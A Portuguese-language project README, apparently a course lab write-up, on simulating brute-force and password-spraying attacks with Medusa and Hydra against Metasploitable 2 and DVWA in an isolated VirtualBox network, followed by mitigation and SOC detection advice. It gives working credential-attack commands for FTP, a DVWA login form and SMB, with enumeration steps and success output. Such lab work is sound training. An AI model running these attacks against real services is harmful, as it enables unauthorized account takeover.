# 🔐 Simulação de Ataques de Força Bruta com Medusa em Ambiente Controlado

Projeto prático de segurança ofensiva e defensiva utilizando **Kali Linux** e a ferramenta **Medusa**, contra ambientes propositalmente vulneráveis (**Metasploitable 2** e **DVWA**). O objetivo é simular ataques de força bruta em diferentes serviços (FTP, formulário web e SMB), compreender como eles funcionam e, principalmente, propor medidas de **prevenção e detecção**.

> ⚠️ **Aviso legal e ético**
> Todos os testes descritos aqui foram executados em um **laboratório isolado**, em uma **rede interna (host-only)** no VirtualBox, contra máquinas virtuais de minha propriedade criadas especificamente para estudo. Testar força bruta ou qualquer técnica de invasão contra sistemas de terceiros **sem autorização expressa é crime** (no Brasil, Lei 12.737/2012 — "Lei Carolina Dieckmann"). Este material tem finalidade exclusivamente educacional.

---

## 📑 Sumário

- [Objetivos de Aprendizagem](#-objetivos-de-aprendizagem)
- [Arquitetura do Ambiente](#-arquitetura-do-ambiente)
- [Ferramentas Utilizadas](#-ferramentas-utilizadas)
- [Preparação das Wordlists](#-preparação-das-wordlists)
- [Cenário 1 — Força Bruta em FTP](#-cenário-1--força-bruta-em-ftp)
- [Cenário 2 — Força Bruta em Formulário Web (DVWA)](#-cenário-2--força-bruta-em-formulário-web-dvwa)
- [Cenário 3 — Password Spraying em SMB](#-cenário-3--password-spraying-em-smb)
- [Medidas de Mitigação](#-medidas-de-mitigação)
- [Detecção (Visão SOC)](#-detecção-visão-soc)
- [Conclusão e Aprendizados](#-conclusão-e-aprendizados)
- [Estrutura do Repositório](#-estrutura-do-repositório)
- [Referências](#-referências)

---

## 🎯 Objetivos de Aprendizagem

Ao concluir este projeto, fui capaz de:

- Compreender ataques de força bruta em diferentes serviços (FTP, Web, SMB);
- Utilizar o Kali Linux e o Medusa para auditoria de segurança em ambiente controlado;
- Documentar processos técnicos de forma clara e estruturada;
- Reconhecer vulnerabilidades comuns e propor medidas de mitigação;
- Entender o "outro lado": como essas tentativas aparecem em logs e como detectá-las.

---

## 🖧 Arquitetura do Ambiente

Duas máquinas virtuais no **VirtualBox**, conectadas por uma **rede interna (host-only)**, sem acesso à internet — garantindo total isolamento.

| Máquina | Função | Sistema | IP (exemplo) |
|---|---|---|---|
| **Atacante** | Executa os ataques | Kali Linux | `192.168.56.101` |
| **Alvo** | Hospeda os serviços vulneráveis | Metasploitable 2 (com DVWA) | `192.168.56.102` |

> 📌 **Ajuste os IPs** conforme a configuração da sua rede host-only. Para descobrir o IP de cada VM, use `ip addr` (Kali) e `ifconfig` (Metasploitable).

**Diagrama da topologia:**

```
┌─────────────────┐        Rede Interna / Host-Only        ┌──────────────────────┐
│   Kali Linux    │  ◄──────────────────────────────────►  │   Metasploitable 2   │
│  (Atacante)     │           192.168.56.0/24              │  FTP · DVWA · SMB    │
│ 192.168.56.101  │                                         │   192.168.56.102     │
└─────────────────┘                                         └──────────────────────┘
```

### Validação da conectividade

```bash
ping -c 4 192.168.56.102
```

---

## 🧰 Ferramentas Utilizadas

| Ferramenta | Uso no projeto |
|---|---|
| **Medusa** | Força bruta paralela em FTP e SMB |
| **Hydra** | Força bruta em formulário web (DVWA) |
| **Nmap** | Enumeração de portas e serviços do alvo |
| **enum4linux** | Enumeração de usuários via SMB/NetBIOS |
| **FTP client** | Validação manual dos acessos obtidos |

### Reconhecimento inicial com Nmap

Antes de qualquer ataque, identifiquei os serviços expostos no alvo:

```bash
nmap -sV 192.168.56.102
```

Portas relevantes encontradas: **21/FTP**, **80/HTTP (DVWA)**, **139 e 445/SMB**.

---

## 📝 Preparação das Wordlists

Para os testes, criei wordlists simples com usuários e senhas comuns (incluindo credenciais padrão conhecidas do Metasploitable):

**Lista de usuários (`users.txt`):**

```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
```

**Lista de senhas (`pass.txt`):**

```bash
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```

> 💡 A flag `-e` do `echo` interpreta `\n` como quebra de linha, gerando um valor por linha. Em cenários reais, wordlists maiores como a `rockyou.txt` (já inclusa no Kali em `/usr/share/wordlists/`) são mais eficazes.

---

## 🎯 Cenário 1 — Força Bruta em FTP

O FTP (porta 21) transmite credenciais em **texto puro**, sem criptografia, o que o torna um alvo clássico.

### Comando

```bash
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M ftp -t 6
```

**Explicação das flags:**

| Flag | Significado |
|---|---|
| `-h` | Host alvo (IP) |
| `-U` | Arquivo com a lista de **usuários** (maiúsculo = arquivo) |
| `-P` | Arquivo com a lista de **senhas** (maiúsculo = arquivo) |
| `-M` | Módulo/serviço a atacar (`ftp`) |
| `-t` | Número de threads (tentativas em paralelo) |

> 💡 Letra **maiúscula** (`-U`/`-P`) = arquivo com lista; letra **minúscula** (`-u`/`-p`) = um único valor direto.

### Resultado

A credencial válida é identificada na linha marcada como **`ACCOUNT FOUND ... [SUCCESS]`** (as demais tentativas aparecem como `ACCOUNT CHECK`):

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```

> 🔎 Para filtrar apenas o sucesso no meio da saída:
> ```bash
> medusa -h 192.168.56.102 -U users.txt -P pass.txt -M ftp -t 6 | grep -i success
> ```

### Validação do acesso

Confirmação manual do login obtido:

```bash
ftp 192.168.56.102
# Usuário: msfadmin
# Senha:   msfadmin
```

---

## 🎯 Cenário 2 — Força Bruta em Formulário Web (DVWA)

O **DVWA (Damn Vulnerable Web Application)** possui um módulo específico de *Brute Force*. Como o formulário envia dados via HTTP, consegui automatizar as tentativas com o **Hydra**.

### Pré-requisitos

1. DVWA configurado com nível de segurança **Low** (`DVWA Security → Low`);
2. Login prévio no DVWA para obter o **cookie de sessão** (`PHPSESSID`), pois a página de brute force exige estar autenticado.

O cookie pode ser copiado via **DevTools → Network → requisição → aba Headers → `Cookie`**, ou na aba *Application/Storage*.

### Comando

```bash
hydra 192.168.56.102 -l admin -P pass.txt \
  http-get-form "/dvwa/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:Username and/or password incorrect.:H=Cookie: PHPSESSID=b1f4a7c9e2d83f06a5c1e9b7d4f20a86; security=low"
```

**Partes importantes do comando:**

- `-l admin` → testa o usuário fixo `admin`;
- `-P pass.txt` → percorre a lista de senhas;
- `^USER^` e `^PASS^` → marcadores que o Hydra substitui a cada tentativa;
- `Username and/or password incorrect.` → **string de falha**; o Hydra considera sucesso quando essa mensagem **não** aparece;
- `H=Cookie:` → envia o cookie de sessão, obrigatório no DVWA.

### Resultado

```
[80][http-get-form] host: 192.168.56.102   login: admin   password: password
```

> 📌 Credencial padrão do DVWA: `admin / password`. O ataque demonstra como a ausência de proteções (CAPTCHA, limite de tentativas) permite automação total do login.

---

## 🎯 Cenário 3 — Password Spraying em SMB

Diferente da força bruta tradicional (muitas senhas contra **um** usuário), o **password spraying** testa **uma senha comum contra vários usuários** — estratégia que reduz o risco de bloqueio de conta.

### Passo 1 — Enumeração de usuários

```bash
enum4linux -a 192.168.56.102
```

A enumeração revela os usuários locais do sistema, que alimentam a `users.txt`.

### Passo 2 — Ataque de spraying

```bash
medusa -h 192.168.56.102 -U users.txt -p "msfadmin" -M smbnt
```

> 💡 Note o `-p` **minúsculo**: uma única senha testada contra todos os usuários da lista — a essência do password spraying.

### Resultado

```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```

---

## 🛡️ Medidas de Mitigação

Para cada vulnerabilidade explorada, as principais contramedidas:

### Geral (todos os serviços)
- **Políticas de senha forte**: comprimento mínimo, complexidade e proibição de senhas comuns/padrão;
- **Bloqueio de conta (account lockout)** após N tentativas falhas;
- **Rate limiting / throttling**: atrasar ou limitar tentativas por IP;
- **MFA (autenticação multifator)** sempre que possível;
- **Trocar todas as credenciais padrão** imediatamente após a instalação.

### FTP
- Substituir FTP por **SFTP/FTPS** (criptografados);
- Desabilitar **login anônimo** se não for necessário;
- Restringir acesso por IP (firewall).

### Formulário Web (DVWA)
- Implementar **CAPTCHA** após tentativas falhas;
- **Limite de tentativas** por sessão/IP;
- Mensagens de erro **genéricas** (não revelar se o usuário existe);
- Monitoramento de tentativas de login anômalas.

### SMB
- Desabilitar versões legadas (**SMBv1**);
- Aplicar **política de bloqueio de conta**;
- Segmentar a rede e restringir o acesso à porta 445.

---

## 🔍 Detecção (Visão SOC)

Todo ataque de força bruta deixa um rastro característico nos logs. Saber reconhecê-lo é a base do trabalho de um analista de SOC.

**Padrão típico:** múltiplas tentativas de autenticação falhas, do mesmo IP, no mesmo serviço, em curto intervalo de tempo.

| Serviço | Onde procurar | Evento de falha |
|---|---|---|
| FTP | `/var/log/vsftpd.log` | `530 Login incorrect` |
| SSH | `/var/log/auth.log` | `Failed password for ...` |
| Web | logs do Apache/Nginx | rajada de `POST`/`GET` no endpoint de login |
| SMB | logs de segurança | falhas de autenticação repetidas |

**Exemplo de regra de detecção (conceito SIEM):**
> "Gerar alerta quando houver **mais de 10 falhas de autenticação** do **mesmo IP de origem** em **menos de 60 segundos**."

Ferramentas como **Fail2ban** automatizam a resposta, banindo temporariamente o IP após X falhas — unindo detecção e mitigação.

---

## 📚 Conclusão e Aprendizados

Este projeto me permitiu vivenciar o ciclo completo de uma auditoria de segurança em ambiente controlado: do **reconhecimento** (Nmap) à **exploração** (Medusa/Hydra), passando pela **validação** dos acessos e culminando nas **recomendações de defesa**.

Principais aprendizados:
- Serviços sem criptografia (como FTP e HTTP) expõem credenciais trivialmente;
- Credenciais padrão e senhas fracas continuam sendo a porta de entrada mais explorada;
- A diferença prática entre **força bruta** e **password spraying**;
- Como o mesmo conhecimento ofensivo serve para **detectar e prevenir** — a mentalidade do SOC.

---

## 📂 Estrutura do Repositório

```
.
├── README.md
└── wordlists/
    ├── users.txt
    └── pass.txt
```

> 💡 A inclusão de capturas de tela (em uma pasta `images/`) é **opcional**. Caso queira enriquecer o portfólio, basta criar a pasta e referenciar as imagens nos respectivos cenários.

---

## 🔗 Referências

- [Medusa — Documentação oficial (Foofus)](http://foofus.net/goons/jmk/medusa/medusa.html)
- [DVWA — Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Metasploitable 2 — Rapid7](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [OWASP — Blocking Brute Force Attacks](https://owasp.org/www-community/controls/Blocking_Brute_Force_Attacks)

---

> Projeto desenvolvido como parte do desafio prático da **DIO (Digital Innovation One)**.
